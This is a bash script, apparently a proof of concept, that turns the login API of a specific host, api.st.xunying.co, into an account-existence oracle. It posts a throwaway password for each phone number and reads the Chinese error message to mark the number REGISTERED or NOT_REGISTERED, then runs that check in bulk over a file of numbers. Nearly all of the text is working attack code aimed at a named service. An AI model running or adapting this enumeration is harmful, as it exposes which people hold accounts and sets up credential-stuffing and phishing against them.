# xunying /api/v1/login 未认证账号存在性枚举 oracle
# 适用：api.st.xunying.co 同类自研 JSON API（mobile + password 表单登录）
# 结论：msg 二分 —— 「密码错误」= 已注册，「用户不存在」= 未注册；无 token / 无图形码 / 不发短信

HOST="api.st.xunying.co"
PROBE_PASS='Zz9!oracle_1x'          # 一次性错误口令，任意，不要复用真实口令

post_login() {                       # $1 = mobile
  curl -sS --noproxy '*' --http1.1 -m 10 -X POST "https://${HOST}/api/v1/login" \
       -H 'Content-Type: application/x-www-form-urlencoded' \
       --data "mobile=$1&password=${PROBE_PASS}"
}

echo "== Step1 阳性对照（已注册测试号，应为「密码错误」）=="
post_login 19900000015; echo

echo "== Step2 阴性对照（未注册号，应为「用户不存在」）=="
post_login 18237762375; echo

echo "== Step3 批量判定 =="
while read -r m; do
  [ -z "$m" ] && continue
  r=$(post_login "$m")
  msg=$(printf '%s' "$r" | sed -n 's/.*"msg":"\([^"]*\)".*/\1/p')
  case "$msg" in
    密码错误)     v=REGISTERED ;;
    用户不存在)   v=NOT_REGISTERED ;;
    *)           v=UNKNOWN ;;
  esac
  printf '%s\t%s\t%s\n' "$m" "$v" "$r"
done < mobiles.txt
